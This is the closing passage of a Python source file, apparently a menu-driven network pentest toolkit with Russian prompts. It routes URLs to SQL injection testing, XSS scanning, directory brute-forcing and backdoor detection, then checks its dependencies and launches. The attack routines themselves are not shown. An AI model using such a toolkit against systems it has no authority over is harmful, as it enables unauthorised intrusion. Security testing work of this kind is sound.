                    url = input(f"{Colors.CYAN}[*] URL с параметром (?id=): {Colors.RESET}")
                    self.tester.sql_injection_test(url)
                
                elif choice == '29':
                    url = input(f"{Colors.CYAN}[*] URL с параметром (?q=): {Colors.RESET}")
                    self.tester.xss_scanner(url)
                
                elif choice == '31':
                    url = input(f"{Colors.CYAN}[*] Базовый URL: {Colors.RESET}")
                    self.tester.directory_bruteforce(url)
                
                elif choice == '32':
                    self.tester.backdoor_detector(self.target)
                
                else:
                    print(f"{Colors.YELLOW}[!] Модуль '{choice}' не реализован или неверный выбор{Colors.RESET}")
                    print(f"{Colors.GRAY}[*] Доступные: 1-23, 26-32, 90-93, 99{Colors.RESET}")
                
                input(f"\n{Colors.GRAY}[*] Нажмите Enter для продолжения...{Colors.RESET}")
                self.print_banner()
                print(f"{Colors.GREEN}[+] Текущая цель: {self.target}{Colors.RESET}")
            
            except KeyboardInterrupt:
                print(f"\n{Colors.CYAN}[*] Прерывание...{Colors.RESET}")
                break
            except ValueError as e:
                print(f"{Colors.RED}[!] Ошибка ввода: {e}{Colors.RESET}")
            except Exception as e:
                print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
                import traceback
                traceback.print_exc()

# ============================================================
# ЗАПУСК
# ============================================================

def main():
    print(f"{Colors.CYAN}[*] Проверка зависимостей...{Colors.RESET}")
    
    if not Config.HAS_SCAPY:
        print(f"{Colors.YELLOW}[!] Scapy не установлен. Некоторые модули недоступны.{Colors.RESET}")
        print(f"{Colors.YELLOW}    Установка: pip install scapy{Colors.RESET}")
    
    if not Config.HAS_REQUESTS:
        print(f"{Colors.YELLOW}[!] Requests не установлен. OSINT и HTTP модули недоступны.{Colors.RESET}")
        print(f"{Colors.YELLOW}    Установка: pip install requests{Colors.RESET}")
    
    if not Config.HAS_DNSPYTHON:
        print(f"{Colors.YELLOW}[!] Dnspython не установлен. DNS модули недоступны.{Colors.RESET}")
        print(f"{Colors.YELLOW}    Установка: pip install dnspython{Colors.RESET}")
    
    if not Config.HAS_PARAMIKO:
        print(f"{Colors.YELLOW}[!] Paramiko не установлен. SSH модули недоступны.{Colors.RESET}")
        print(f"{Colors.YELLOW}    Установка: pip install paramiko{Colors.RESET}")
    
    time.sleep(1)
    
    archnet = ArchNet()
    archnet.run()

if __name__ == "__main__":
    main()
